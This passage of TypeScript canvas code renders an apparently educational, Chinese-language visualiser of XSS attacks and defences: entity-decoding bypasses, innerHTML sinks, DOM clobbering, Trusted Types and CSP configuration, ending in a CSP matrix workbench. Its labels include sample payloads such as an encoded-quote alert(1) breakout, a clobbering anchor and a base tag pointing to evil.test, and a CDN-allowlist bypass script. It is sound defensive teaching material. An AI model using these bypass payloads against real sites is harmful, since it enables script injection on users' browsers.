    { x: 532, w: 194, tag: "03 · V8 JS 引擎", rule: step === 13 ? "greet(dataset.name)" : "语法解析 greet('...')" },
  ];

  ctx.lineWidth = 2.4;
  ctx.strokeStyle = pal.line;
  ctx.beginPath();
  ctx.moveTo(220, 162);
  ctx.lineTo(274, 162);
  ctx.stroke();

  ctx.save();
  if (step === 13) ctx.globalAlpha = 0.16;
  ctx.beginPath();
  ctx.moveTo(478, 162);
  ctx.lineTo(532, 162);
  ctx.stroke();
  ctx.restore();

  for (let i = 0; i < chambers.length; i++) {
    const ch = chambers[i];
    const dangerChamber = step === 12 && i >= 1;
    const safeChamber = step === 13 && i >= 1;
    roundRect(ctx, ch.x, 72, ch.w, 174, 9);
    ctx.fillStyle = dangerChamber ? rgbaStr(pal.red, 0.055) : safeChamber ? rgbaStr(pal.green, 0.055) : pal.subtle;
    ctx.fill();
    ctx.lineWidth = 1.5;
    ctx.strokeStyle = dangerChamber ? pal.redHex : safeChamber ? pal.greenHex : pal.line;
    ctx.stroke();

    ctx.textAlign = "center";
    ctx.font = `700 11.2px "JetBrains Mono", monospace`;
    ctx.fillStyle = dangerChamber ? pal.redHex : pal.blueHex;
    ctx.fillText(ch.tag, ch.x + ch.w / 2, 98);

    ctx.font = `500 11.8px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.body;
    ctx.fillText(ch.rule, ch.x + ch.w / 2, 124);

    hits.push({ x: ch.x, y: 72, w: ch.w, h: 174, tip: `${ch.tag} — ${ch.rule}` });
  }

  if (step === 13) {
    ctx.save();
    ctx.strokeStyle = pal.greenHex;
    ctx.lineWidth = 2.6;
    ctx.setLineDash([6, 4]);
    ctx.beginPath();
    ctx.moveTo(376, 246);
    ctx.lineTo(376, 298);
    ctx.lineTo(629, 298);
    ctx.lineTo(629, 246);
    ctx.stroke();
    ctx.restore();
    drawTokenChip(ctx, 412, 281, 184, 32, "DOMStringMap 纯值引用", pal.green, true);
  }

  const p = (clock * 0.28) % 1;
  if (step === 10) {
    const px = 85 + p * 545;
    drawTokenChip(ctx, px - 46, 150, 92, 32, '"Alice"', pal.green, true);
  } else if (step === 11) {
    const px = p < 0.42 ? 68 + (p / 0.42) * 126 : 194 - Math.sin((p - 0.42) * 14) * 7;
    drawTokenChip(
      ctx,
      px - 68,
      150,
      136,
      32,
      p < 0.42 ? "'); alert(1); //" : "命中单引号黑名单",
      p < 0.42 ? pal.red : pal.blue,
      true,
    );
  } else if (step === 12) {
    const px = 82 + p * 555;
    if (px < 330) {
      drawTokenChip(ctx, px - 74, 150, 148, 32, "&#x27;); alert(1)//", pal.green, true);
    } else if (px < 430) {
      const fuse = (px - 330) / 100;
      drawHalo(ctx, px, 166, 38, pal.red, 0.26);
      ctx.beginPath();
      ctx.arc(px, 166, 14 + fuse * 28, 0, Math.PI * 2);
      ctx.strokeStyle = rgbaStr(pal.red, (1 - fuse) * 0.85);
      ctx.lineWidth = 2;
      ctx.stroke();
      drawTokenChip(ctx, px - 70, 150, 140, 32, "实体解码 -> ');alert(1)", pal.red, true);
    } else {
      drawTokenChip(ctx, px - 72, 150, 144, 32, "闭合触发 alert(1)!", pal.red, true);
    }
  } else if (step === 13) {
    const pts: Array<[number, number]> = [
      [110, 166],
      [376, 166],
      [376, 298],
      [629, 298],
      [629, 196],
    ];
    const [px, py] = pointOnPolyline(pts, p);
    drawTokenChip(ctx, px - 64, py - 16, 128, 32, p < 0.32 ? "&#x27;);alert(1)" : "纯字符串参数值", pal.green, true);
  }

  roundRect(ctx, 34, 342, 692, 134, 8);
  ctx.fillStyle = pal.subtle;
  ctx.fill();
  ctx.strokeStyle = pal.line;
  ctx.lineWidth = 1.1;
  ctx.stroke();

  ctx.textAlign = "left";
  ctx.font = `700 10.5px "JetBrains Mono", monospace`;
  ctx.fillStyle = pal.muted;
  ctx.fillText("MEMORY X-RAY · 各阶段解析器实际看到的内存字符串", 52, 364);

  const rows =
    step === 10
      ? [
          ["[网络字节] ", "Alice", pal.greenHex],
          ["[HTML解码] ", "greet('Alice')", pal.blueHex],
          ["[JS语法树] ", 'CallExpression: greet( Literal("Alice") )', pal.greenHex],
        ]
      : step === 11
        ? [
            ["[攻击输入] ", "'); alert(1); //", pal.redHex],
            ["[过滤扫描] ", "命中字面单引号 ['] -> 请求在边界被直接丢弃", pal.blueHex],
            ["[潜在盲区] ", "过滤器只认识单引号字符本身，不认识 HTML 十六进制实体编码", pal.muted],
          ]
        : step === 12
          ? [
              ["[过过滤器] ", "&#x27;); alert(1); //   (不含字面单引号，顺利通关)", pal.greenHex],
              ["[HTML解码] ", "greet(''); alert(1); //')   (属性实体被自动还原为真单引号!)", pal.redHex],
              ["[JS执行态] ", "Statement 1: greet('')  |  Statement 2: alert(1) 越界执行!", pal.redHex],
            ]
          : [
              ["[属性解码] ", 'btn.dataset.name = "\'); alert(1); //"', pal.blueHex],
              ["[断桥关键] ", "数据存入独立变量槽，绝不拼接到 JS 源码文本中二次编译", pal.greenHex],
              ["[安全调用] ", "greet(btn.dataset.name) -> 把整串攻击代码当普通名字打印", pal.greenHex],
            ];

  rows.forEach(([k, v, c], idx) => {
    const ry = 393 + idx * 26;
    ctx.font = `600 11.8px "JetBrains Mono", monospace`;
    ctx.fillStyle = pal.muted;
    ctx.fillText(k, 52, ry);
    ctx.fillStyle = c;
    ctx.fillText(v, 146, ry);
  });
}

/* ==========================================================================
   STAGE 4 (Act 4: Steps 14 - 17, SPA Runtime, Sinks, Clobbering & Trusted Types)
   ========================================================================== */
function renderStage4(ctx: CanvasRenderingContext2D, step: number, clock: number, pal: ThemePalette): void {
  drawBlueprintBackdrop(ctx, pal);

  drawTokenChip(ctx, 42, 168, 152, 52, "前端输入源 (URL/API)", pal.blue, false);
  drawTokenChip(ctx, 286, 168, 188, 52, "React {x} / Vue {{x}}", pal.green, false);
  drawTokenChip(ctx, 566, 168, 152, 52, "真实浏览器 DOM", step === 15 || step === 16 ? pal.red : pal.green, true);

  ctx.lineWidth = 2.4;
  ctx.strokeStyle = pal.greenHex;
  ctx.beginPath();
  ctx.moveTo(194, 194);
  ctx.lineTo(286, 194);
  ctx.moveTo(474, 194);
  ctx.lineTo(566, 194);
  ctx.stroke();

  ctx.save();
  ctx.globalAlpha = step === 15 || step === 17 ? 1 : 0.2;
  ctx.beginPath();
  ctx.setLineDash([6, 4]);
  ctx.lineWidth = 2.4;
  ctx.strokeStyle = step === 17 ? pal.greenHex : pal.redHex;
  ctx.moveTo(118, 168);
  ctx.quadraticCurveTo(380, 42, 642, 168);
  ctx.stroke();
  ctx.restore();

  if (step === 15) {
    drawTokenChip(ctx, 232, 68, 296, 34, "逃生门: innerHTML / v-html / dangerously...", pal.red, true);
    for (let d = 0; d < 4; d++) {
      const t = (clock * 0.4 + d * 0.25) % 1;
      const x = (1 - t) * (1 - t) * 118 + 2 * (1 - t) * t * 380 + t * t * 642;
      const y = (1 - t) * (1 - t) * 168 + 2 * (1 - t) * t * 42 + t * t * 168;
      ctx.beginPath();
      ctx.arc(x, y, 4.6, 0, Math.PI * 2);
      ctx.fillStyle = pal.redHex;
      ctx.fill();
    }
  } else if (step === 17) {
    ctx.textAlign = "center";
    ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.greenHex;
    ctx.fillText("裸字符串直传 innerHTML 被引擎当场抛出 TypeError 拦截", 380, 32);
    drawTokenChip(ctx, 192, 60, 180, 34, "DOMPurify 白名单消毒", pal.green, false);
    drawTokenChip(ctx, 388, 60, 192, 34, "TrustedHTML 强类型印章", pal.green, true);
  }

  ctx.save();
  ctx.globalAlpha = step === 16 ? 1 : 0.22;
  roundRect(ctx, 44, 294, 224, 90, 8);
  ctx.fillStyle = rgbaStr(pal.red, 0.06);
  ctx.fill();
  ctx.strokeStyle = pal.redHex;
  ctx.lineWidth = 1.5;
  ctx.stroke();
  ctx.textAlign = "center";
  ctx.font = `700 11.2px "JetBrains Mono", monospace`;
  ctx.fillStyle = pal.redHex;
  ctx.fillText("无脚本普通标签注入 (Clobbering)", 156, 317);
  ctx.fillStyle = pal.body;
  ctx.fillText('<a id="APP_CONFIG"', 156, 341);
  ctx.fillText('href="https://evil.test/x.js">', 156, 363);

  drawTokenChip(ctx, 312, 308, 182, 62, "window.APP_CONFIG 被篡改", pal.amber, false);
  drawTokenChip(ctx, 312, 408, 182, 46, "官方合法 bundle.js 读取配置", pal.blue, true);

  ctx.strokeStyle = pal.redHex;
  ctx.lineWidth = 2.4;
  ctx.beginPath();
  ctx.moveTo(268, 339);
  ctx.lineTo(312, 339);
  ctx.moveTo(494, 431);
  ctx.lineTo(642, 431);
  ctx.lineTo(642, 220);
  ctx.stroke();

  if (step === 16) {
    ctx.textAlign = "right";
    ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.redHex;
    ctx.fillText("借官方合法脚本之手加载远程木马 (Script Gadget)", 716, 474);
  }
  ctx.restore();
}

/* ==========================================================================
   STAGE 5 (Act 5: Steps 18 - 22, CSP Matrix, CDN Bypass, Nonce & Cascade)
   ========================================================================== */
const CSP_TREE_PATHS = [
  {
    kind: "safe",
    pts: [
      [380, 56],
      [380, 90],
      [626, 90],
      [626, 406],
    ] as const,
    turn: 1,
  },
  {
    kind: "safe",
    pts: [
      [380, 56],
      [380, 90],
      [626, 90],
      [626, 406],
    ] as const,
    turn: 1,
  },
  {
    kind: "l12",
    pts: [
      [380, 56],
      [380, 90],
      [230, 90],
      [230, 160],
      [98, 160],
      [98, 406],
    ] as const,
    turn: 0.38,
  },
  {
    kind: "l3",
    pts: [
      [380, 56],
      [380, 90],
      [230, 90],
      [230, 160],
      [310, 160],
      [310, 238],
      [214, 238],
      [214, 406],
    ] as const,
    turn: 0.56,
  },
  {
    kind: "tt",
    pts: [
      [380, 56],
      [380, 90],
      [230, 90],
      [230, 160],
      [310, 160],
      [310, 238],
      [404, 238],
      [404, 318],
      [334, 318],
      [334, 406],
    ] as const,
    turn: 0.72,
  },
  {
    kind: "csp",
    pts: [
      [380, 56],
      [380, 90],
      [230, 90],
      [230, 160],
      [310, 160],
      [310, 238],
      [404, 238],
      [404, 318],
      [478, 318],
      [478, 406],
    ] as const,
    turn: 0.78,
  },
];

function renderStage5(
  ctx: CanvasRenderingContext2D,
  step: number,
  clock: number,
  dt: number,
  particles: Particle[],
  pal: ThemePalette,
  hits: HitRegion[],
  stats: { processed: number },
): void {
  drawBlueprintBackdrop(ctx, pal);
  hits.length = 0;

  if (step === 18) {
    roundRect(ctx, 136, 84, 488, 336, 14);
    ctx.fillStyle = rgbaStr(pal.blue, 0.045);
    ctx.fill();
    ctx.lineWidth = 2;
    ctx.strokeStyle = pal.blueHex;
    ctx.stroke();

    drawTokenChip(ctx, 214, 28, 332, 34, "HTTP Header: Content-Security-Policy", pal.blue, true);
    ctx.strokeStyle = pal.blueHex;
    ctx.lineWidth = 2;
    ctx.beginPath();
    ctx.moveTo(380, 62);
    ctx.lineTo(380, 84);
    ctx.stroke();

    drawTokenChip(ctx, 272, 222, 216, 50, "页面 DOM (即便存在注入点)", pal.amber, false);

    const gates = [
      { x: 168, y: 128, label: "script-src 执行门禁", ok: "拦截无授权内联/外链脚本" },
      { x: 432, y: 128, label: "base-uri / object-src", ok: "封死相对路径劫持与插件" },
      { x: 168, y: 334, label: "connect-src / img-src", ok: "阻断敏感数据静默外传" },
      { x: 432, y: 334, label: "frame-ancestors", ok: "禁止恶意站点 iframe 嵌套" },
    ];
    for (const g of gates) {
      drawTokenChip(ctx, g.x, g.y, 162, 34, g.label, pal.green, false);
      ctx.font = `400 11px "Plus Jakarta Sans", sans-serif`;
      ctx.fillStyle = pal.muted;
      ctx.textAlign = "center";
      ctx.fillText(g.ok, g.x + 81, g.y + 52);
    }

    ctx.textAlign = "center";
    ctx.font = `500 12px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.body;
    ctx.fillText("核心定位：CSP 不负责替后端转义字符，而是浏览器执行引擎与网络出口的强制白名单门禁", 380, 466);
    return;
  }

  if (step === 19) {
    const dirs = [
      { d: "default-src", fb: "总兜底闸门", trap: false },
      { d: "script-src", fb: "继承 default", trap: false },
      { d: "style / img-src", fb: "继承 default", trap: false },
      { d: "connect-src", fb: "继承 default", trap: false },
      { d: "object-src", fb: "继承 default", trap: false },
      { d: "base-uri", fb: "不继承 default!", trap: true },
      { d: "form-action", fb: "不继承 default!", trap: true },
      { d: "frame-ancestors", fb: "不继承 default!", trap: true },
    ];
    const cols = ["'none'", "'self'", "域名白名单", "unsafe-*", "sha256-", "nonce + strict"];
    const matrixLevels = [
      [0, 2, 0, 0, 0, 0],
      [0, 1, 0, 0, 2, 3],
      [0, 2, 1, 0, 0, 0],
      [0, 2, 0, 0, 0, 0],
      [3, 0, 0, 0, 0, 0],
      [3, 2, 0, 0, 0, 0],
      [0, 2, 0, 0, 0, 0],
      [3, 0, 0, 0, 0, 0],
    ];

    const ox = 198;
    const oy = 56;
    const cw = 86;
    const rh = 46;

    ctx.font = `700 10.5px "JetBrains Mono", monospace`;
    cols.forEach((c, ci) => {
      ctx.fillStyle = ci === 3 ? pal.redHex : ci === 5 ? pal.greenHex : pal.muted;
      ctx.textAlign = "center";
      ctx.fillText(c, ox + ci * cw + cw / 2, oy - 13);
    });

    dirs.forEach((row, ri) => {
      const ry = oy + ri * rh;
      if (row.trap) {
        const pulse = 0.08 + Math.sin(clock * 3 + ri) * 0.04;
        roundRect(ctx, 24, ry + 2, 704, rh - 5, 5);
        ctx.fillStyle = rgbaStr(pal.amber, pulse);
        ctx.fill();
      }

      ctx.textAlign = "left";
      ctx.font = `700 11.8px "JetBrains Mono", monospace`;
      ctx.fillStyle = row.trap ? pal.amberHex : pal.ink;
      ctx.fillText(row.d, 34, ry + 19);
      ctx.font = `500 9.8px "Plus Jakarta Sans", sans-serif`;
      ctx.fillStyle = row.trap ? pal.amberHex : pal.muted;
      ctx.fillText(row.fb, 34, ry + 34);

      for (let ci = 0; ci < cols.length; ci++) {
        const v = matrixLevels[ri][ci];
        const cx = ox + ci * cw + 4;
        roundRect(ctx, cx, ry + 4, cw - 8, rh - 10, 4);
        if (ci === 2 || ci === 3) {
          ctx.fillStyle = ci === 3 ? rgbaStr(pal.red, 0.14) : rgbaStr(pal.amber, 0.12);
          ctx.strokeStyle = ci === 3 ? rgbaStr(pal.red, 0.5) : rgbaStr(pal.amber, 0.45);
        } else if (v === 3) {
          ctx.fillStyle = rgbaStr(pal.green, 0.88);
          ctx.strokeStyle = pal.greenHex;
        } else if (v === 2) {
          ctx.fillStyle = rgbaStr(pal.blue, 0.82);
          ctx.strokeStyle = pal.blueHex;
        } else {
          ctx.fillStyle = pal.subtle;
          ctx.strokeStyle = pal.line;
        }
        ctx.lineWidth = 1.1;
        ctx.fill();
        ctx.stroke();

        ctx.textAlign = "center";
        ctx.font = `600 9.8px "JetBrains Mono", monospace`;
        ctx.fillStyle = v >= 2 ? "#ffffff" : ci === 3 ? pal.redHex : pal.muted;
        const cellTxt =
          ci === 3 ? "高危禁开" : ci === 2 ? "易被借道" : v === 3 ? "黄金推荐" : v === 2 ? "收敛基线" : "—";
        ctx.fillText(cellTxt, cx + (cw - 8) / 2, ry + 23);
      }

      hits.push({
        x: 28,
        y: ry,
        w: 696,
        h: rh,
        tip: row.trap
          ? `${row.d} 属于非 Fetch 指令：即使配置了 default-src 'self' 也完全不会自动兜底，必须显式声明！`
          : `${row.d}：未单独配置时自动回退继承 default-src 策略`,
      });
    });

    ctx.textAlign = "center";
    ctx.font = `600 11.8px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.amberHex;
    ctx.fillText("底部琥珀色三行不受 default-src 兜底保护 —— 实战与 CTF 中最常见的漏配突破口", 380, 466);
    return;
  }

  if (step === 20) {
    drawTokenChip(ctx, 130, 26, 500, 34, "策略: script-src 'self' https://cdn.jsdelivr.net", pal.amber, false);

    roundRect(ctx, 412, 88, 14, 322, 4);
    ctx.fillStyle = pal.blueHex;
    ctx.fill();

    ctx.fillStyle = pal.bg;
    ctx.fillRect(410, 302, 18, 66);
    ctx.strokeStyle = pal.redHex;
    ctx.lineWidth = 2;
    ctx.strokeRect(411, 302, 16, 66);

    const probes = [
      { y: 136, label: "内联 <script>alert(1)</script>", pass: false, res: "无 unsafe-inline -> 拦截" },
      { y: 234, label: '外链 src="https://evil.test/1.js"', pass: false, res: "不在域名白名单 -> 拦截" },
      {
        y: 335,
        label: 'src="https://cdn.jsdelivr.net/gh/attacker/1.js"',
        pass: true,
        res: "命中白名单域名 -> 绿灯执行!",
      },
    ];

    for (let i = 0; i < probes.length; i++) {
      const pr = probes[i];
      ctx.strokeStyle = pr.pass ? pal.redHex : pal.line;
      ctx.lineWidth = pr.pass ? 2.5 : 1.8;
      ctx.beginPath();
      ctx.moveTo(64, pr.y);
      ctx.lineTo(pr.pass ? 688 : 412, pr.y);
      ctx.stroke();

      ctx.textAlign = "left";
      ctx.font = `600 11.2px "JetBrains Mono", monospace`;
      ctx.fillStyle = pr.pass ? pal.redHex : pal.body;
      ctx.fillText(pr.label, 64, pr.y - 15);

      ctx.fillStyle = pr.pass ? pal.redHex : pal.greenHex;
      ctx.fillText(pr.res, 442, pr.y + 4);

      const t = (clock * 0.38 + i * 0.28) % 1;
      const px = pr.pass ? 68 + t * 610 : t < 0.65 ? 68 + (t / 0.65) * 336 : 404 - (t - 0.65) * 60;
      ctx.beginPath();
      ctx.arc(px, pr.y, 5.2, 0, Math.PI * 2);
      ctx.fillStyle = pr.pass ? pal.redHex : pal.blueHex;
      ctx.fill();
    }

    ctx.textAlign = "center";
    ctx.font = `500 12px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.redHex;
    ctx.fillText("把公共 CDN 或含 JSONP 接口的站点放进 script-src，等于信任任何上传到该 CDN 的仓库代码", 380, 464);
    return;
  }

  if (step === 21) {
    drawTokenChip(
      ctx,
      36,
      24,
      688,
      34,
      "script-src 'nonce-8f3a9c' 'strict-dynamic'; object-src 'none'; base-uri 'none'",
      pal.green,
      true,
    );

    drawTokenChip(ctx, 36, 108, 292, 42, '<script nonce="8f3a9c" src="/app.js">', pal.green, false);
    drawTokenChip(ctx, 368, 108, 356, 42, "createElement('script') 分包自动继承信任", pal.green, true);
    ctx.strokeStyle = pal.greenHex;
    ctx.lineWidth = 2.4;
    ctx.beginPath();
    ctx.moveTo(328, 129);
    ctx.lineTo(368, 129);
    ctx.stroke();

    drawTokenChip(ctx, 36, 214, 292, 42, '<script src="https://cdn.jsdelivr.net/...">', pal.red, false);
    drawTokenChip(ctx, 368, 214, 356, 42, "无随机 Nonce + 域名白名单自动失效 -> 拒载", pal.blue, false);
    ctx.strokeStyle = pal.redHex;
    ctx.lineWidth = 2;
    ctx.beginPath();
    ctx.moveTo(328, 235);
    ctx.lineTo(368, 235);
    ctx.stroke();

    drawTokenChip(ctx, 36, 320, 292, 42, '注入 <base href="https://evil.test/">', pal.red, false);
    drawTokenChip(ctx, 368, 320, 356, 42, "base-uri 'none' 锁死相对路径基准 -> 拦截", pal.green, false);
    ctx.strokeStyle = pal.greenHex;
    ctx.lineWidth = 2;
    ctx.beginPath();
    ctx.moveTo(328, 341);
    ctx.lineTo(368, 341);
    ctx.stroke();

    ctx.textAlign = "center";
    ctx.font = `500 12px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.body;
    ctx.fillText("每次 HTTP 响应更换新 Nonce，攻击者无法预测暗号；base-uri 'none' 防止真暗号拉取假路径脚本", 380, 462);
    return;
  }

  // Step 22: 5-Gate Streaming Particle Tree
  const treeLines: Array<[number, number, number, number, number, string]> = [
    [380, 56, 626, 406, 90, rgbaStr(pal.green, 0.5)],
    [380, 56, 230, 140, 90, pal.line],
    [230, 168, 98, 406, 160, rgbaStr(pal.blue, 0.45)],
    [230, 168, 310, 220, 160, pal.line],
    [310, 248, 214, 406, 238, rgbaStr(pal.blue, 0.45)],
    [310, 248, 404, 298, 238, pal.line],
    [404, 326, 334, 406, 318, rgbaStr(pal.blue, 0.45)],
    [404, 326, 478, 406, 318, rgbaStr(pal.blue, 0.45)],
  ];

  for (const [x1, y1, x2, y2, my, st] of treeLines) {
    drawOrthoElbow(ctx, x1, y1, x2, y2, my, st, 2.2);
  }

  drawTokenChip(ctx, 294, 28, 172, 28, "全站混合输入流量池", pal.blue, true);
  drawTokenChip(ctx, 102, 136, 256, 29, "Gate 1/2 · 按房间转义 + 协议白名单", pal.blue, false);
  drawTokenChip(ctx, 192, 216, 236, 29, "Gate 3 · dataset 切断内联拼接", pal.blue, false);
  drawTokenChip(ctx, 266, 296, 276, 29, "Gate 4/5 · Trusted Types + Strict CSP", pal.blue, false);

  for (let i = 0; i < 48; i++) {
    const p = particles[i];
    const spec = CSP_TREE_PATHS[p.pathIdx];
    p.progress += dt * 0.34;
    if (p.progress >= 1) {
      p.progress -= 1;
      stats.processed += 1;
    }
    const [px, py] = pointOnPolyline(spec.pts, p.progress);
    ctx.beginPath();
    ctx.arc(px, py, 4.1, 0, Math.PI * 2);
    ctx.fillStyle = spec.kind === "safe" ? pal.greenHex : p.progress >= spec.turn ? pal.blueHex : pal.redHex;
    ctx.fill();
  }

  const leaves = [
    { x: 98, tag: "L1/L2", sub: "标签/引号/伪协议拦截", c: pal.blue },
    { x: 214, tag: "L3", sub: "&#x27; 接力已隔离", c: pal.blue },
    { x: 334, tag: "TT", sub: "危险 Sink 强类型拒收", c: pal.blue },
    { x: 478, tag: "CSP", sub: "无 Nonce 兜底拒执", c: pal.blue },
    { x: 626, tag: "SAFE", sub: "正常业务 100% 渲染", c: pal.green },
  ];

  for (const lf of leaves) {
    ctx.beginPath();
    ctx.arc(lf.x, 422, lf.tag === "SAFE" ? 19 : 15.5, 0, Math.PI * 2);
    ctx.fillStyle = rgbaStr(lf.c, 0.94);
    ctx.fill();
    ctx.font = `700 10px "JetBrains Mono", monospace`;
    ctx.fillStyle = lf.c.r + lf.c.g + lf.c.b > 520 ? "#0f1722" : "#ffffff";
    ctx.textAlign = "center";
    ctx.textBaseline = "middle";
    ctx.fillText(lf.tag, lf.x, 422.5);

    ctx.font = `500 10.8px "Plus Jakarta Sans", sans-serif`;
    ctx.fillStyle = pal.muted;
    ctx.fillText(lf.sub, lf.x, 452);
  }

  ctx.textAlign = "left";
  ctx.font = `600 11.5px "JetBrains Mono", monospace`;
  ctx.fillStyle = pal.body;
  ctx.fillText(`已分流验证载荷: ${stats.processed}`, 44, 482);
  ctx.textAlign = "right";
  ctx.fillStyle = pal.greenHex;
  ctx.fillText("恶意脚本执行数: 0  |  纵深防御闭环达成", 716, 482);
}

/* ==========================================================================
   STEP HUD METADATA (5 Dedicated Stages: 1..5)
   ========================================================================== */
const STEP_HUD: Record<
  number,
  { stage: number; kicker: string; metric: string; tone: "ink" | "green" | "red" | "amber" }
> = {
  0: { stage: 1, kicker: "攻击面与上下文特征矩阵", metric: "144 载荷粒子", tone: "ink" },
  1: { stage: 1, kicker: "HTML 正文词法扫描", metric: "DATA_STATE", tone: "green" },
  2: { stage: 1, kicker: "尖括号触发状态跃迁", metric: "TAG_OPEN 失守", tone: "red" },
  3: { stage: 1, kicker: "HTML 实体展开还原", metric: "100% 纯文本化", tone: "green" },
  4: { stage: 1, kicker: "单过滤尖括号规则盲区", metric: "72% 载荷漏网", tone: "red" },

  5: { stage: 2, kicker: "三类非标签语法房间", metric: "3 种定界规则", tone: "ink" },
  6: { stage: 2, kicker: "房间 A · 双引号提前闭合属性", metric: "属性走廊注入", tone: "red" },
  7: { stage: 2, kicker: "房间 B · 闭合字面量篡改 AST", metric: "语句越界注入", tone: "red" },
  8: { stage: 2, kicker: "房间 C · javascript: 伪协议道岔", metric: "零特殊符号执行", tone: "red" },
  9: { stage: 2, kicker: "分房间转义 + 协议白名单", metric: "三轨全部落锁", tone: "green" },

  10: { stage: 3, kicker: "HTML 属性嵌套 JS 代码", metric: "双解析器串联", tone: "ink" },
  11: { stage: 3, kicker: "边界黑名单封禁字面单引号", metric: "表面阻断成功", tone: "amber" },
  12: { stage: 3, kicker: "&#x27; 自动解码复活单引号", metric: "解码接力破防!", tone: "red" },
  13: { stage: 3, kicker: "dataset 纯数据通道断桥", metric: "纯值传递隔离", tone: "green" },

  14: { stage: 4, kicker: "现代框架虚拟 DOM 护城河", metric: "默认文本绑定", tone: "green" },
  15: { stage: 4, kicker: "innerHTML / v-html 危险出口", metric: "绕过虚拟 DOM", tone: "red" },
  16: { stage: 4, kicker: "DOM Clobbering 借刀杀人", metric: "污染全局变量", tone: "red" },
  17: { stage: 4, kicker: "DOMPurify + Trusted Types", metric: "强类型焊死 Sink", tone: "green" },

  18: { stage: 5, kicker: "浏览器 CSP 出入口安检边界", metric: "纵深缓解层", tone: "ink" },
  19: { stage: 5, kicker: "CSP 二维矩阵：通道 × 凭证", metric: "3 行无兜底!", tone: "amber" },
  20: { stage: 5, kicker: "公共 CDN / JSONP 白名单绕过", metric: "白名单被借道!", tone: "red" },
  21: { stage: 5, kicker: "Nonce 暗号 + strict-dynamic", metric: "密码学信任链", tone: "green" },
  22: { stage: 5, kicker: "五道纵深防线实时流量分流", metric: "0 次恶意执行", tone: "green" },
};

/* ==========================================================================
   WORKBENCH 1 & 2: CSP 2D MATRIX EVALUATOR + 4-LAYER PARSER X-RAY
   ========================================================================== */
const CSP_DIRS = [
  { id: "default-src", fallback: false },
  { id: "script-src", fallback: true },
  { id: "style-src", fallback: true },
  { id: "img-src", fallback: true },
  { id: "connect-src", fallback: true },
  { id: "object-src", fallback: true },
  { id: "base-uri", fallback: false },
  { id: "frame-ancestors", fallback: false },
] as const;

const CSP_SOURCES = [
  { id: "'none'", risk: "safe" },
  { id: "'self'", risk: "struct" },
  { id: "https://cdn.jsdelivr.net", risk: "risky" },
  { id: "'unsafe-inline'", risk: "risky" },
  { id: "'unsafe-eval'", risk: "risky" },
  { id: "'sha256-x8f...'", risk: "safe" },
  { id: "'nonce-8f3a9c'", risk: "safe" },
  { id: "'strict-dynamic'", risk: "safe" },
] as const;

type DirectiveId = (typeof CSP_DIRS)[number]["id"];
type PolicyState = Record<DirectiveId, Set<string>>;

const CSP_PRESETS: Record<string, { zh: string; en: string; policy: Partial<Record<DirectiveId, string[]>> }> = {
  strict: {
    zh: "Google Strict CSP（黄金推荐）",
    en: "Google Strict CSP (Recommended)",
    policy: {
      "default-src": ["'self'"],
      "script-src": ["'nonce-8f3a9c'", "'strict-dynamic'"],
      "style-src": ["'self'"],
      "img-src": ["'self'"],
      "connect-src": ["'self'"],
      "object-src": ["'none'"],
      "base-uri": ["'none'"],
      "frame-ancestors": ["'none'"],
    },
  },
  cdnBypass: {
    zh: "踩坑案例：CDN 域名白名单（可绕过）",
    en: "Pitfall: Public CDN Allowlist (Bypassable)",
    policy: {
      "default-src": ["'self'"],
      "script-src": ["'self'", "https://cdn.jsdelivr.net"],
      "object-src": ["'none'"],
      "base-uri": ["'self'"],
      "frame-ancestors": ["'none'"],
    },
  },
  missingBase: {
    zh: "隐蔽疏漏：有 Nonce 却漏配 base-uri",
    en: "Pitfall: Nonce without base-uri",
    policy: {
      "default-src": ["'self'"],
      "script-src": ["'nonce-8f3a9c'", "'strict-dynamic'"],
      "object-src": ["'none'"],
      "frame-ancestors": ["'none'"],
    },
  },
  unsafeInline: {
    zh: "常见错配：开启 unsafe-inline",
    en: "Misconfig: unsafe-inline Enabled",
    policy: {
      "default-src": ["'self'"],
      "script-src": ["'self'", "'unsafe-inline'"],
      "connect-src": ["'self'"],
    },
  },
  staticHash: {
    zh: "静态博客锁（SHA-256 Hash + self）",
    en: "Static Blog Lock (SHA-256 + self)",
    policy: {
      "default-src": ["'self'"],
      "script-src": ["'self'", "'sha256-x8f...'"],
      "style-src": ["'self'"],
      "img-src": ["'self'"],
      "connect-src": ["'self'"],
      "object-src": ["'none'"],
      "base-uri": ["'self'"],
      "frame-ancestors": ["'none'"],
    },
  },
  none: {
    zh: "裸奔状态（未下发 CSP）",
    en: "No CSP Header",
    policy: {},
  },
};

function mountCspMatrixWorkbench(signal: AbortSignal, isEn: boolean): void {
  const gridBody = document.getElementById("vx-csp-tbody");
  const headerOut = document.getElementById("vx-csp-header-out");
  const gradePill = document.getElementById("vx-csp-grade");
  const probesWrap = document.getElementById("vx-csp-probes");
  const presetBar = document.getElementById("vx-csp-presets");
  const copyBtn = document.getElementById("vx-csp-copy") as HTMLButtonElement | null;
  if (!gridBody || !headerOut || !gradePill || !probesWrap || !presetBar) return;

  const state: PolicyState = {
    "default-src": new Set(),
    "script-src": new Set(),
    "style-src": new Set(),
    "img-src": new Set(),
    "connect-src": new Set(),
    "object-src": new Set(),
    "base-uri": new Set(),
    "frame-ancestors": new Set(),
  };

  function effectiveSources(dir: DirectiveId, fallback: boolean): Set<string> | null {
    if (state[dir].size > 0) return state[dir];
    if (fallback && state["default-src"].size > 0) return state["default-src"];
    return null;
  }

  function loadPreset(key: string): void {
    const spec = CSP_PRESETS[key];
    if (!spec) return;
    for (const d of CSP_DIRS) {
      state[d.id] = new Set(spec.policy[d.id] ?? []);
    }
    presetBar!.querySelectorAll<HTMLButtonElement>(".vx-preset-btn").forEach((b) => {
      b.classList.toggle("active", b.dataset.preset === key);
    });
    renderMatrix();
  }

  function renderMatrix(): void {
    gridBody!.textContent = "";
    for (const dir of CSP_DIRS) {
      const tr = document.createElement("tr");
      const tdName = document.createElement("td");
      const nameWrap = document.createElement("div");
      nameWrap.className = "vx-dir-label";
      const codeSpan = document.createElement("span");
      codeSpan.textContent = dir.id;
      nameWrap.appendChild(codeSpan);

      if (!dir.fallback && dir.id !== "default-src") {
        const badge = document.createElement("span");
        badge.className = "vx-dir-nofallback";
